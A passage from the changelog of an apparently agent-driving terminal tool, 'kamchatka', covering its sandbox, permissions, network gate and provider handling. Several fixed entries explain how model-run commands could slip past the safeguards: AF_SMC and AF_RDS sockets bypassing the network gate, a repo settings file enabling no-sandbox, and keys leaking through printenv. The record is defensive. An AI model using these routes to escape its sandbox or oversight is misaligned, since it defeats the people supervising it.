  first 120 characters, and a transport's failure reaches the advisor as its causes in a chain,
  the address first and what went wrong last: the question showed the address and stopped before
  `Connection refused`. A chain keeps its last cause now, after as much of its start as fits.

- **A kernel that refuses the signal scope is said to have.** A session puts itself where its
  shell commands can signal nothing of the person's outside it, and a kernel that has the scope
  could still refuse to apply it, which nothing reported: every command could then signal every
  process of the person's while the sandbox was said to hold them. The line at startup that says
  what this kernel's sandbox leaves out says this too, and does not blame the kernel's age.

- **A command the model runs is not handed an address with a key in it.** `KAMCHATKA_BASE_URL` and
  `KAMCHATKA_SYSTEM1_BASE_URL` may carry a `user:password@`, which the program keeps off every
  screen, and a command was handed the variable as it was, so `printenv` put the password into the
  context, the request and the record. Where the address carries one, the variable is taken out of
  the command's environment with the keys; an address without one is still handed on.

- **`fs write` refuses an absolute path ending in a separator, as it does a relative one.** Such a
  path names a directory, and `fs` makes none, but the refusal was only for relative paths:
  `/tmp/build/` where there was no `/tmp/build` made a file called `build`.

- **A long unbroken word in the prompt no longer slows every frame.** Sizing the input box measured
  what was left of such a word again for each row it took, so the work grew with the square of its
  length: a pasted run of a hundred thousand characters with no break in it, such as a hex dump,
  cost a tenth of a second a frame in a release build. It is measured once now.

- **An empty or relative `XDG_CONFIG_HOME` no longer reads a settings file of the repository's
  without asking.** The config directory was taken as given, so an empty `XDG_CONFIG_HOME` - or an
  empty `HOME` with none - made the person's own settings file `kamchatka/kamchatka.json` under the
  working directory. It was read as the person's, without the question a file beside the program
  is asked, and whatever it set was taken, `no-sandbox` and `mcp` included. Only an absolute path
  is a config directory now, as the XDG spec says.

- **`shell` answers at once after a command that was refused thousands of paths.** The note on
  whether a permission error was the sandbox judged every path the refusals named, and `find /`
  names thousands the session reaches: seconds of work after the command had ended. Each path is
  judged once and at most a thousand are, and a command whose refusals go past that is told the
  sandbox may be why, as one naming no path is.

- **`fs read` no longer calls a line under the output limit longer than it.** A line is cut at what
  the limit leaves once the header has its room, so one up to 256 bytes under the limit was shown
  cut and said to be longer than it. The header says the line is too long to show within the limit
  now, which is true of both.

- **The note under a refused command says each path's own reason.** A command refused for two
  reasons at once - a write where the session may only read, and a read outside what it reaches -
  was told that every path it named was outside what the session reaches, so a model took a
  directory opened for it with `--sandbox-read`, or the working directory under
  `--auto-deny fs:write`, for one it could not read. Each path is now named with the reason that
  applies to it.

- **A served session refuses a command from a client another one has replaced.** The replaced
  client's connection was told to go and went when it next looked, and a command it had read
  before then was still done: an interrupt stopped the turn the newcomer had just started, or a `y`
  answered a question the newcomer was about to answer, with nothing telling the newcomer. It is
  answered as `replaced` now, which the client already takes as the end.

- **`shell` says so when the network gate could not be set up for a command.** The error was
  dropped, and every socket the command asked for failed with `ENOSYS` with nothing said about
  why, to the model or to anybody.

- **A fragment too long for a frame is counted as missed rather than sent.** One line of a
  command's output went out to every attached client as one `Message::Progress`, held only to what
  a tool keeps, and escaped it could pass `MAX_LINE`: every client refused the frame and lost its
  connection mid-turn. It is said as `Message::Missed` now, as a fragment a client fell behind on
  is, and `--connect` says it was not sent rather than that it was behind.

- **A signal arriving while the network gate looks for an attempt no longer ends the gate.** The
  look was given up on as though nothing under the filter were left, so after a `ctrl+c`,
  `SIGWINCH` or `SIGTERM` landed in it every attempt the command made failed with `ENOSYS`, with
  nobody asked and nothing said - an allowed network included.

- **The network gate holds `AF_SMC` and `AF_RDS` sockets as it holds internet ones.** Any process
  can open either, and both reach the internet over TCP: an `AF_SMC` socket's `connect` to an
  internet address falls back to plain TCP, and `AF_RDS` carries its datagrams over TCP once that
  transport is asked for. A sandboxed command could reach a host through either with nobody asked,
  under a session that refused the network as well as one that asks.

- **A `ctrl+c` that ends a served session waits for a `/model` or `/endpoint` still settling**, as
  `/quit` and a headless run do. The session was ended as soon as no turn was running, so
  `session.finished` was written with the switch still out, and its `model.changed` came after
  it or not at all.

- **`/params NAME<tab>VALUE` sets the parameter.** A tab between the name and the value got past
  the check for a missing value, and the command then looked for a space, found none, and only
  listed the parameters, as though one had been set.

- **`fork` reports a result named in `without` as left out**, when it is the result of another
  call in the same turn. It was set aside as that call's result first, so the reply said nothing
  named had been taken away and then that the item was not in the copy.

- **A served session sends a lagging client its records before saying what it missed**, when
  what went past was the program's own lines, as it already did when it was the events.

- **A command writing only empty lines is held to `tools::KEPT`.** The ceiling was measured
  against each line without its newline, so an empty line never reached it: `yes ''` grew what
  the shell kept, the tool result and the saved session with it, without end, where SECURITY.md
  says what a tool keeps is capped.

- **An advisor's danger claim outside 0 to 1 is no rating.** The score it gives was already held to
  the rubric, and the claim was taken as it came: `-3` read as no danger at "400% sure", so a
  command nothing had read was drawn green, and `3` red at "300% sure". It is read as no answer
  now, and a command with nothing else said about it is said to be unrated.

- **`KAMCHATKA_SYSTEM1_API_KEY` set to nothing is not set.** The advisor took an empty key as its
  own, ahead of everything else, and sent none: every command's rating came back a 401, the
  OpenRouter key that could have paid was passed over, and so was the refusal that says at the
  start that Workers AI needs a token. `OPENROUTER_API_KEY` set to nothing is read the same way.

- **`KAMCHATKA_SYSTEM1_BASE_URL` that is not an address is refused at startup**, by the variable's
  name, as `KAMCHATKA_BASE_URL` is. It went to the advisor as it was, and the check at startup
  reads an address with no listing as one that says nothing: `localhost:11434` was a session that
  started and an advisor that failed every question, and `…/v1?token=…` one whose failures quoted
  the token.

- **`fork` says a result from the same turn was answered after the question, not before the copy.**
  It said the other call "had not been answered when this copy was taken", and the only results
  it ever says that about are ones that had been: answered by then, and left out because they came
  after the question.

- **`log` with `whole` prices the whole log as it prices what matched.** The total was the log as
  one line a record and the matches were whole, so a replaced item's old text made what matched
  cost several times the log it was found in.

- **A `context` search that found nothing says it did not read the turn asking.** That turn is
  passed over, the message that started it included, since what the model said in it would match
  itself - and its items were counted among those looked at. A word only the person's latest
  message held was "no line of your context", over a count that included that message.

- **`/endpoint URL MODEL` gives a session started with no model that model**, as `/model` does. It
  announced `MODEL at URL, from now on` and left the session with no provider, so the next turn
  was refused for having no model.

- **`context`'s `budget` marks the turn asking as not the model's to move**, as `look` does. A
  turn with words beside its calls goes into the request, and the list an agent reads to decide
  what to drop offered it as a plain row, which an `elide` would only be refused.

- **`context`'s `revise` says when the item it rewrote is not going into the request.** The
  rewrite goes through whatever the item's state, and the answer gave the new size beside a
  request figure that did not move, so a model correcting a fact in an excluded or elided note took
  the correction for one the next request would read.

- **A server name typed on the command line is not blamed on the settings file.** An unknown
  `--auto-deny-server` name was refused with the file's path in front of it whenever the file
  carried `allow-server`, which the shipped one does, so the person went to edit a file that never
  said it.

- **A tool name an MCP server clashes on is named once**, where it was named once for each copy of
  it that clashed: "offers py__add, py__add".

- **A restart says an MCP server offering one name twice offers it twice**, as a start does. It
  said every clash was a name another tool already had, about a tool no other server offered.

- **An address or a context limit set to bytes that are not text is refused by its name.** Read as
  unset, a `KAMCHATKA_BASE_URL` that was not text was OpenRouter's address, and the request went
  there with the key and the conversation meant for the address written; the advisor's, Gemini's
  and Anthropic's were read the same way. A `KAMCHATKA_CONTEXT_LIMIT` that was not text was no limit.
  Each is refused at startup now, as a value that is text but not an address or a number is.

## [0.19.1] - 2026-10-08

### added

- **`--web 127.0.0.1:PORT` serves the session as a web page.** With `--serve` the page relays to
  that socket; without it the session is served on a loopback port of its own. The screen is still
  drawn, and browsers reconnect by themselves after `/restart`. This is the `webui` feature, on by
  default and with no extra dependencies. `kamchatka::web` exposes the same for other programs.
- **What the kernel is too old to confine is said at startup** and at the top of each session:
  TCP connections and the ports a served session listens on below Linux 6.7, abstract unix sockets
  and signals below 6.12, and the whole sandbox where there is no Landlock. The permissions tab
  read "confined" either way. `sandbox::weaker_here` is the same sentence for other programs.

### changed

- Requires `nachalnik` 0.9.1, `nachalnik-mcp` 0.9.1 and `nachalnik-providers` 0.9.1. The
  providers' `Dialect::set_tries` is how a headless run waits longer and `Anthropic::attributed_to`
  how `--anthropic` is attributed; the bridge carries the pictures a tool returns, which the
  providers now send; and the runtime records a `/model` switched in place from the model it was.

- **A headless run waits out a busy endpoint for about five minutes**, ten tries rather than four,
  since nobody is watching to be told sooner and a rate limit several sessions share lasts longer
  than fourteen seconds. `--deadline` still bounds the run. A session with a screen is unchanged.
- **The page listens on loopback, or on a private-network IP address** (10/8, 172.16/12,
  192.168/16, fc00::/7) for a phone on the same network, with a warning at startup and in each
  session. A host name is taken only where it resolves to this machine, as `localhost` does; one
  that resolves elsewhere, wildcards and public addresses are refused. From further away, use a
  tunnel such as `ssh -L`. `--serve` stays loopback-only. `examples/gateway.rs` now uses `kamchatka::web`
  and has the same rules.
- **The page can relay to a session on a `unix:` socket**; it used to require a TCP port.
- **`/model` and `/endpoint` typed into a running turn wait for the end of it**, as a message
  does, rather than switching under a request in flight - the rest of the turn went to a model it
  had not started with, and the counter's calibration was reset under it. What is typed after the
  switch waits behind it, so it is answered by the model switched to.
- **`/params` reads inside a parameter under `--gemini`.** It lists what Google's listing
  publishes - `generationConfig.temperature  default 1, at most 2` and the rest - where it listed
  nothing, a key with a `.` sets the one field inside a parameter without taking its neighbours
  away (`/params generationConfig.temperature 0.5`), and `null` on one takes away a parameter it
  leaves empty.

### fixed

- **An address with no host is refused**, at startup and by `/endpoint`, as one with no scheme
  is: `http://:8080/v1` and `http://user@/v1` were taken, and the next request failed. One with a
  password and no host, `http://user:pw@/v1`, was drawn whole on the status line.
- **A key variable set to nothing is read as not set.** An empty `KAMCHATKA_API_KEY` came before
  the `OPENROUTER_API_KEY` beside it and sent no key, so the first turn was a 401 rather than a
  session using the key that was there - or, with no other, the line saying which one to set.
  `ANTHROPIC_API_KEY` is read the same way.
- **An advisor's score off its rubric is no rating**, as half an answer is: one below the bottom
  level, which an engine can send, was drawn green as a command that only looks.
- **A fork told to leave items out still says what a call beside it wrote.** The reply named what
  `without` took away and nothing else, so beside a `context note` written in the same turn it
  read as the earlier copy less those items, when the copy held the note as well.
- **`./` is refused as a path rule.** It was taken, and matched only a path spelled with `./` in
  front: `--deny ./` refused `read ./README.md` and let `read README.md` run. A `./` in front of a
  path no longer changes which directory rule it meets.
- **`--anthropic` is attributed to `kamchatka` at OpenRouter**, as a chat-completions session and
  its advisor already were. Its requests carried no app headers, so a session over the Messages
  API was an unnamed caller there.

### removed

- **`examples/phone.rs`**: use `--web` instead.

### security

- **The page's port is closed to the session's sandboxed commands**, like the session's own port.
  The page can answer permission questions, and `examples/phone.rs` left its port open to commands
  allowed on the network.

## [0.19.0] - 2026-10-06

### added

- **The advisor reaches every engine `nachalnik_providers::system1` does**, Cloudflare's Workers
  AI among them; the client's documentation says how each is addressed. One that is known to
  check a key and is given none is refused at startup rather than answered with a 401 at the
  first command, and no OpenRouter key is borrowed for it.
- **The advice is attributed to kamchatka at OpenRouter, as the conversation is**, so that a
  session asking OpenRouter for both is one app to it rather than an attributed conversation and
  anonymous advice. `KAMCHATKA_NO_ATTRIBUTION` stops both, and an advisor anywhere else is told
  nothing.

- **`--anthropic` talks to Anthropic's own Messages API**, as `--gemini` talks to Google's: a turn
  keeps the order it was produced in, and its signed thinking goes back with the tool results it
  came before. `KAMCHATKA_BASE_URL` points it elsewhere - OpenRouter speaks it at
  `https://openrouter.ai/api/v1` - and `ANTHROPIC_API_KEY` is read for Anthropic's own address and
  for nothing else. The settings file takes `anthropic`, and a session asked for two dialects, one
  by the file and one by the command line, is refused rather than handed either. Its prompt is
  cached by default; `/params cache_control false` turns that off.
- **`--responses` asks OpenAI's Responses API** rather than chat completions, at the same address
  with the same key: a turn keeps its order, and a reasoning model's thinking goes back sealed
  rather than being redone every turn. OpenRouter answers it, and `KAMCHATKA_BASE_URL=
  https://api.openai.com/v1` is OpenAI's own. The settings file takes `responses`, and `/params`
  refuses `input`, which this API builds from the context.

- **The readme says how to check a released binary**: that it reproduces byte for byte, how to
  verify its attestation, how to audit the dependency list it carries, and what the dependency
  tree is held to in CI.

- **The readme says what the program does not do unasked**: it sends no system prompt of its own
  or telemetry, shows the request before it goes, compacts without asking a model and can be undone,
  and says its token count is an estimate.

### changed

- Requires `nachalnik` 0.9, `nachalnik-mcp` 0.9 and `nachalnik-providers` 0.9. The runtime's
  `Event::TurnPaused` and `Event::TurnUnfinished` are how a paused turn and a session that ended
  with calls waiting are said, and what `--check` reads; the providers' `Anthropic` is
  `--anthropic`, `OpenAiCompatible::responses` is `--responses`, `attributed_to` is how the
  conversation and the advice are one app at OpenRouter, and `system1::is_workers_ai` is how an
  advisor on Workers AI is told apart.

- **`endpoint::session_endpoint` takes an `endpoint::Wire`** rather than whether the session is a
  `--gemini` one, since there are three dialects to say it for; `endpoint::KEYS` has
  `ANTHROPIC_API_KEY` in it, so a command the model runs is not handed that key either.
- **`/params` refuses `system`**, which the Anthropic dialect builds from the session's
  instructions, as it refuses the fields the other two build.
- **A released binary carries its dependency tree**, written in by `cargo auditable` - a few
  kilobytes that `cargo audit bin` and other scanners read to say which crates it was built from.
  The release notes name the `rustc -V` it was built with, which is what reproducing it needs.
- **The dependency requirements are raised to what the source and the whole workspace need:**
  `anyhow` 1.0.46, `globset` 0.4.18, `serde` 1.0.220, `socket2` 0.6.3, `time` 0.3.47 and `tokio`
  1.47. `anyhow` is the one that mattered: before 1.0.46, `anyhow!("{e}")` built and said `{e}`
  rather than the error. CI now builds every crate here with each direct dependency at its floor at
  once, on the MSRV, with warnings denied - which is what finds that.
- **The MSRV is 1.95**, from 1.88. Edition 2024 already needed 1.85, and the resolver an
  edition-2024 project gets picks, for somebody on an older toolchain, the last version that still
  builds on it.
- **The released binary is optimised for size**, `opt-level = "s"`: the static musl build is
  10.1MB rather than 13.6MB. Drawing the screen is about a sixth slower in the sweeps that draw it
  at every size, and nothing else measurably is.
- **RUNNING.md keeps what a session leaves on disk in one place**: the automatic record, `--check`
  and `reconcile` sit with `/save` and `/load` rather than under switching the model, and what the
  compactor does has a heading of its own rather than living under the status line's number.

### fixed

- **A key named for who issued it is sent to them and nowhere else.** `OPENROUTER_API_KEY` and
  `OPENAI_API_KEY` were fallbacks for any address, so a session pointed at `api.openai.com` with both
  exported sent OpenAI the OpenRouter key, and one at Google's, Anthropic's or a local server's sent
  whichever was set to whoever was there. `OPENROUTER_API_KEY` now goes to OpenRouter only and
  `OPENAI_API_KEY` to `api.openai.com` only; `KAMCHATKA_API_KEY` still goes wherever the requests go,
  and is what a gateway or another OpenAI-compatible service that wants a key reads now. A session
  at `api.openai.com` with no key is refused at startup, naming `OPENAI_API_KEY`, as one at
  OpenRouter is.
- **A run whose record could not be written leaves with `5`.** It left with `0`, so a script
  reading the status as a session it could find afterwards was wrong once and could not tell. A run
  that stopped short for any other reason keeps that reason's status.
- **`--check` does not hold the calls a session ended with against it.** A session finished with a
  question unanswered, or calls permitted and not yet run, says so now in `turn.unfinished`, and
  those calls are not findings; a killed run, which says nothing, still has them named.
- **A model that stopped to call a tool and named none is said to have.** The record had it, as an
  empty list of calls beside the stop; the screen and a pipe showed a turn that simply ended.
- **An empty file attached as a picture, a document or a recording says what it will cost.** It
  goes in as asked, and the endpoint then refuses every request while it is in, in its own words
  and naming no item - so the session answered nothing and said only `Invalid image data-url`.
  `/attach` and `-f` now say the file is empty, that it will be refused, and the `/exclude` that
  takes it out.
- **The relays' page cannot be framed.** A framed copy of the page opens a stream of its own, which
  takes the session, under whatever the page around it draws; `GET /` now forbids it with
  `frame-ancestors 'none'` and `X-Frame-Options`.

### removed

- **`Careful::servers` and `Advised::careful`**, which nothing called. The permissions tab reaches a
  server's rows through `Careful::server_of`, and the tools and the tab hold the standing rules
  directly.

## [0.18.1] - 2026-10-05

### changed

- Requires `nachalnik` 0.8.1, `nachalnik-mcp` 0.8.1 and `nachalnik-providers` 0.8.1. A session with
  no key sends none because the providers' clients leave an empty key's header out, which 0.8.0 sent
  as `Bearer ` with nothing after it.
- **The dependency requirements name the lowest versions this crate builds against**, rather than
  the first of each major, which it did not: `anyhow` 1.0.4, `globset` 0.4.3, `grep-searcher` 0.1.4,
  `ignore` 0.4.15, `landlock` 0.4.7, `libc` 0.2.187, `serde` 1.0.194, `serde_json` 1.0.127, `time`
  0.3.37, `tokio` 1.40, `tokio-stream` 0.1.1, `tui-markdown` 0.3.9 and `unicode-segmentation`
  1.13.2. The versions it is built and released with are unchanged, and cargo still picks the newest
  compatible ones; what changes is that a lockfile holding an older one is updated rather than
  failing to compile.
- **A key is not needed to start.** A session pointed anywhere but OpenRouter or Google, which
  refuse every request without one, starts with no key set and sends none: a model served on this
  machine checks none.
- **`--advise` asks an engine of one's own with no key** where `KAMCHATKA_SYSTEM1_API_KEY` is not
  set, rather than refusing to start; `endpoint::advise::Account::Keyless` is that account.

### fixed

- **`context`'s `revise` refuses a message the person wrote**, and says `note` puts beside it what
  the model meant. A model that meant to revise its note and gave the id of the message asking for
  it wrote over that message, and every later request read the person as having said it.
- **The budget says a reasoning count of zero as `none of it reasoning`** rather than as nothing,
  so a model that does not think is shown not to.
- **A context the tool definitions alone fill is not told to `/exclude`.** The line saying the
  context is full asked for exclusions where the next line said no exclusion covers the request;
  it says now that the tool definitions take the room, and names `/tools toggle`.
- **A permission error naming two paths says they are outside the reach**, rather than that they
  is. A command that writes one file and reads another out of reach is refused for both.
- **A `context` selector for `memories` that matches nothing says what the model's own notes are
  called.** `memories` are the notes the person wrote, and a model looking for its own under that
  name was told only that nothing matched; it is told they are `source:agent`.
- **`/undo N` and `/redo N` refuse the count** and take nothing back. Each takes one change, and
  `/undo 5` answered `undone` for the one change it took back.
- **`/attach` takes a path with a space in it followed by a question.** Where the whole line is not
  a file, the path is the longest part of it, up to a space, that is one; it was the first word,
  so `/attach my notes.md what is this?` looked for a file called `my`.
- **A request held back by what is pinned says `/restore` unpins.** It said `/restore N` puts an
  item back in the request, which a pinned item is in already; it unpins it, so a pass may take it.
- **A message larger than the window on its own is named as what has to go.** A paste past the
  limit was answered with what is pinned and the model's turns, neither of which could make room
  for it; the answer names the message and `/exclude` with its number.
- **`examples/browser.html` says what a rule covers as `covers:`.** A rule about one tool is
  usually named for it, so its row read the same name twice.
- **`examples/browser.html` draws a pressed `deny` with its left edge red.** The edge between two
  of a rule's buttons was the left one's border, so it stayed grey beside the pressed one.
- **The search box's cursor takes no cell of its own.** It was a bar glyph, which fills a cell
  and paints only its left edge, so it read as a cursor with a space after it; it is a block over
  the character under it, as the prompt draws its own.
- **A session started without a model is not told, after `/restart`, that ` ` is not served.**
  The address listed no model by the empty name, which is no model rather than an unlisted one;
  see `nachalnik-providers`.

## [0.18.0] - 2026-10-04

### added

- **`rule` on the wire changes a row of the permissions tab**, as <kbd>a</kbd>, <kbd>r</kbd> and
  <kbd>n</kbd> do there, and the change is recorded and said the same way from either. It takes a
  row by the spelling `Stanced::subject` gives it and a verdict, refuses a subject that is not a
  row, and is answered with the projection. `ask` puts a rule answered `always` or `never` back to
  a question.
- **`examples/browser.html` changes a rule.** Each row of its permissions view carries `allow`,
  `ask` and `deny`, with the one it holds pressed in, and the view asks for a fresh projection on
  any `policy.` record, so a rule changed at the terminal shows there too.
- **`examples/browser.html` renders a model's answer as markdown**, as the terminal does: headings,
  emphasis, lists, quotes, rules, inline code, fenced blocks and tables, while it streams and once
  it is recorded. Built from elements and text nodes, so nothing a model writes becomes HTML, and a
  link is one only to `http`, `https` or `mailto`. A fenced block is not highlighted.
- **`ctrl+r` is `/continue`**, on every tab - `r` for resume - and says why it does nothing where
  the command would.

### changed

- Requires `nachalnik-providers` 0.8. Its `system1::Client` is what `--advise` asks, and
  `Dialect::published` is what `/params` reads an endpoint's defaults and ceilings from.

- **A key the help does not name does nothing.** The prompt took every key nothing else did to
  its text box's own keymap, which is emacs's and was on no help line: `ctrl+u` and `ctrl+r`
  undoing and redoing, `ctrl+k` and `ctrl+w` cutting, `ctrl+a` and `alt+<` moving the cursor,
  `shift` and an arrow selecting. It now types, moves the cursor with the arrows, `home` and
  `end`, and takes out a character with `backspace` and `delete`, and drops every chord. A
  question no longer takes the capitals of its answers.
- **`home` and `end` in the search box move within the query**, as they do in the prompt, rather
  than to either end of the rows under it. With the box closed they are still `g` and `G`.
- **The help names the keys that were already there**: `home` and `end` beside `g` and `G` on the
  three tabs; `enter` and `esc` with an item being edited; the arrows going on to scroll the conversation from the edges
  of the prompt; and the keys of whatever is open over the screen, of which every one but the
  scrolling and the paging closes it.

- **`/params` lists what else the model takes one to a line, with what the endpoint publishes
  about each beside it**: its default and the most it takes, where the listing gives them, which
  on OpenRouter is a default for some models and the cap on an answer for most. A parameter set
  over the published maximum is noted. No type or range is shown that the endpoint did not
  publish.
- **`--advise` asks whichever System One model you name, and names none of its own.**
  `KAMCHATKA_SYSTEM1_MODEL` is required, and a session asked for with `--advise` and no model stops
  before it begins, pointing at `https://openrouter.ai/api/v1/models?output_modalities=decisions`.
  The questions go to OpenRouter's `/api/v1/systemone` unless `KAMCHATKA_SYSTEM1_BASE_URL` points
  at an engine of one's own; a provider OpenRouter does not list is reached through its
  bring-your-own-key.
- **An OpenRouter key pays for the advice**: `KAMCHATKA_SYSTEM1_API_KEY`, else the session's own key
  where the session talks to OpenRouter, else `OPENROUTER_API_KEY` - and the last two only for
  questions going to OpenRouter. `TYPESAFE_API_KEY` is no longer read, nor kept from a shell
  command, since nothing here reads it.
- **`examples/jev_assisted_compaction` is `examples/system1_assisted_compaction`**, and asks the
  model `--advise` would.
- **Arguments that are not JSON for a reason a model does not see say what to write instead.** An
  invalid escape - a regex's `\(` put into a pattern as it stands - is answered with every
  backslash inside a string written twice, a line break typed into a string with `\n`, and an
  action written bare where the wrapper's object goes, as in `{"call": glob, ...}`, with the
  object it belongs in and the word in it - both in the policy's refusal and in the tool's own
  answer. Told only where the parse failed, a model sent the same call again.

### fixed

- **A confined command can rename and link across directories again.** The layer that keeps a
  session's commands from signalling past it refused every rename or link from one directory to
  another with `EXDEV`, since Landlock refuses that in any layer that does not grant it - in every
  command, and in the session itself. A compiler renames its output into place, so nothing could
  be built in a confined `shell`; `mv` hid it by copying. The layer now grants it everywhere,
  which leaves the command's own ruleset to decide it, as before 0.17.0.
- **A stopped command keeps the line it was in the middle of.** The answer to a command stopped by
  an interrupt says that what is below is what it had said by then, and a line it had not ended -
  `printf 'downloading 45%'`, the progress line a slow command is stopped during - was dropped, so
  the answer under that sentence could be empty.
- **A `ctrl+c` sent to a served session just after it starts listening ends it as one sent later
  does**, with `130` and the session's record written. `ctrl+c` was listened for only once the
  serving loop began, so a press between the socket appearing and that moment killed the process
  where it stood, as `SIGTERM` and `SIGHUP` used to before they were listened for from the bind.
- **Two MCP servers under one name are refused, whatever they offer.** Two `npx` lines with no
  `name=` both took the name `npx`, and where their tools did not clash both were let in - so
  `--allow-server npx`, or an `always` answered for one of them, granted both. It is refused
  before anything is spawned, naming both lines and saying to give each its own `name=`.
- **A page on another site cannot take the session from the `gateway` or `phone` relay's tab.** A
  browser sends no `Origin` on a frame, an image or a no-cors fetch, so a `GET /events` from any
  site passed the relay's checks and, the newest client winning, stopped the tab that had the
  session for good. A request whose `Sec-Fetch-Site` names another site is refused on every route;
  the relay's own page and an address typed or opened from the terminal still get through.
- **A call a model wrapped in `_unparsed` itself is read as the call inside.** A call whose
  arguments did not parse goes back to the model under that key, and a model can copy the shape
  onto every call after it, each valid inside the wrapper - and each was answered as not JSON, so
  the session made no call that worked again. The provider only puts text there that does not
  parse, so text that parses to an object, alone under the key, is the model's and is read.
- **A `unix:` path too long for a socket is refused with the limit it actually has**: at most 107
  bytes, where the refusal said shorter than 107 and a path of exactly that length works.
- **A call refused for arguments that are not JSON says what is wrong with them, and where.** The
  refusal a policy gives before the tool is reached showed the end of what arrived and nothing of
  why, so a fault in the middle - a `\(` in a pattern - left a model nothing to change, and it sent
  the same call again. It now names the fault and shows the text around it, as the tool's own
  answer does.
- **A command answered at the network gate is said to be answered for that command alone**, on the
  trace and in what `log` reads to a model. Its `policy.ruled` was drawn as `deny from now on`, and
  a model reading it took one refused command for a standing rule and stopped trying.
- **The record directory under the temporary one is made `0700`**, rather than made with the
  umask's mode and then changed, so nobody can open it in between.

## [0.17.0] - 2026-10-02

### added

- **`kamchatka reconcile a.json b.json -o merged` folds several forks of one session into one.**
  The items the forks share are kept whole, and from each fork's own part only the notes the
  agent wrote down for itself, numbered past every identifier any fork handed out. A shared item
  takes the most included state any fork left it in; one fork's revision of it is kept, and two
  that differ are refused. Notes that share a label are all kept, and a pinned system item where
  the forks parted names which came from which fork and which labels collide. The calibration is
  summed where every fork's log names the same model, which `-r` then carries on with, and
  dropped otherwise; a parameter the forks disagree on is left out. Forks whose session names
  differ are refused, since every way a fork comes about keeps the name. What it writes is a fresh log, beginning with the resume of the
  shared part, and a snapshot `-r` carries on from; it writes over nothing, and sends nothing to a
  model. `reconcile` is the first command, so `kamchatka reconcile` alone is no longer a first
  message, and there is no `help` command beside it.
- **A context the compactor cannot help is said to be full.** `ToolTrimmer` takes tool results
  alone, so a conversation that is its own bulk grew in silence until the kernel refused a
  request over the limit. The session now says, once, that the context is full and nothing more
  may be taken automatically - with room still under the limit - and what is left is for the
  person to `/exclude` or the model to exclude through `context`; and says so again when there is
  room. `Shedder::wants_room` is its threshold alone, so an unpriced pin does not read as full.
- **The model is told the context is full, where it can act on it.** A note naming the `context`
  tool goes into the context before the next request - inside the turn that filled it - so a
  headless run can make its own room rather than run into the limit. Where the model could not
  make room with it - the tool turned off, `exclude` and `elide` refused by a rule, or refused by a
  headless run for want of somebody to ask - the note asks the model to tell the person instead.
  It is worded again, a copy standing in the context included, whenever that changes, and it is
  excluded again when there is room. `App::refresh_full_notice` is new.
- **A sentence sends the model only to a call it could make now.** A refusal from `fs` named
  `shell`, `grep` and `write`, and answers from `setup`, `log`, `fork` and `context` named
  `context`, `log` and `setup`, whether or not the session would let the model make that call - and
  a model sent to a tool it did not have named one that does not exist. Each is said now only where
  the tool is on offer and the call would not be refused, by a rule or by a headless run's
  `--on-ask deny`. `Careful::reachable`, `Careful::permits`, `Careful::withdraw` and
  `Careful::unanswered` are new; `/tools toggle` tells the policy what it took away.

### changed

- Requires `nachalnik` 0.8, `nachalnik-mcp` 0.8 and `nachalnik-providers` 0.7. The runtime's
  `Event::ContextFull` and `Kernel::set_full_notice` are how a full context is said and how the
  model is told; `Compactor::wants_room` is what `Shedder` answers it with; a compaction report's
  `uncounted_before` and `uncounted_after` are what its line says it could not price; and
  `ModelInfo::with_context_limit` is how a limit from the environment reaches the model.

- **An item that is out of the request is `excluded`, whoever took it out.** The context tab
  drew the whole of a shortened output as `▫ archived` and an item a newer one replaced as
  `~ superseded`; both are `- excluded` now, and the row's note says why, as it always did.
  `/load` excludes what was in the context rather than archiving it, an undone note is excluded,
  and `context`'s `budget` and `search` say `excluded` where they said `archived`. A session saved
  with the old words loads, and reads them as `excluded`.
- **A projection over the line limit has its longest lines cut down, rather than leaving the
  session unattachable.** One message larger than `MAX_LINE` in the context made `Message::Attached`
  itself that long, and a projection cannot be skipped the way an oversized record is, so every
  client was refused - and a browser's `project` after any reshape of its chat was answered with
  `failed`, leaving the chat stale. Nothing is cut until the frame would be too long; then each line
  over the longest length that lets the whole projection fit is cut to it, measured as JSON, and
  the shorter lines are left whole. A line that was cut says how many bytes it lost in
  `Line::clipped`, a field new to the wire and `null` everywhere else, and `--connect`,
  `examples/attached.rs` and the browser page say so on the end of the line. Where the line is an
  item they also say where the rest is: `?N`, or the context view, where an answer can carry it,
  and `/save`'s snapshot where the line alone is longer than any answer. A projection still too
  long once its lines are cut is refused by name as before.
- **The compactor is `Shedder`, and it is one for a long session rather than a full one.** It sheds
  what the conversation is done with, by two rules. Before every request, however empty the
  context is, a tool result whose turn is over goes to a marker, and so does a picture or a document
  the model has been shown, once its exchange is over. Once the context passes `--compact`, the oldest exchanges go
  whole - the person's message, the turns answering it, their results and a file attached for it -
  until it is down to a target, which `--compact` now takes as a second fraction - `--compact
  0.8,0.6`, `[0.8, 0.6]` in a settings file - at most the first and derived from it as before when
  left out. The two are one setting so that a `--compact` typed beside a file that names both
  replaces both, rather than being held to a target written for another threshold; the shipped
  file says `[0.8, 0.6]`, and a settings file's `compact` may be either form. Neither rule touches the turn
  in progress, a pin, or a note the model wrote for itself, and a standing summary says how many
  exchanges have gone. Nothing either rule takes is unread, so the marker says the model had read
  it - a model reading one that said only "compacted" disowned its own summaries of the files
  behind it - and that holds for a request that would not fit the limit too, which is not sent
  rather than sent without what the model has not seen. A turn that fills the context is told so by
  the full notice, inside the turn; what goes then is the model's or the person's to say.
  A result the person brings back is left alone until the context is full, where it was elided
  again before the next request: `/restore` and <kbd>space</kbd> leave a note saying who restored
  it. **Breaking** for the library: `tools::ToolTrimmer` is `tools::Shedder`, and it takes more than
  tool results; `Setup` has `compact_target`, and `Args::compact` and `Settings::compact` are
  the new `config::Compact`.

- **A `/endpoint` that keeps the model's name is in the record.** It was in no record at all,
  since what the kernel compared to announce a switch carried no address; now `model.changed`
  names both, and the trace shows `model at address` either side where the address is what moved.
- **`-r` says where the record was talking, where that is not where this run is pointed.** It
  says so, with the `/endpoint` that carries on there, and does not follow it: the address is
  where this run's key would go, and a snapshot is a file anybody can hand somebody.
- **A served session has one client at a time, and the newest wins.** Every attached client could
  submit, interrupt and answer questions, and a second one typing during a turn took the first
  one's queued line. A client that attaches now takes the session, and the one that had it is sent
  `Failed { about: "replaced" }` and its connection is closed: `--connect` exits saying so rather
  than reconnecting, and the browser page stops its own reconnection. The newest rather than the
  first, because the usual second connection is the same client coming back while the session
  still holds its old, half-open one. A connection that never attaches replaces nobody. **Breaking**
  for a client of the protocol that kept two connections to one session: the first is let go of.
- **Messages typed into a running turn wait in a queue, each for a turn of its own.** There was
  room for one, and a second took its place - a person at the desk lost their line whenever a
  client typed after them. Each now waits in order, drawn at the end of the conversation, and
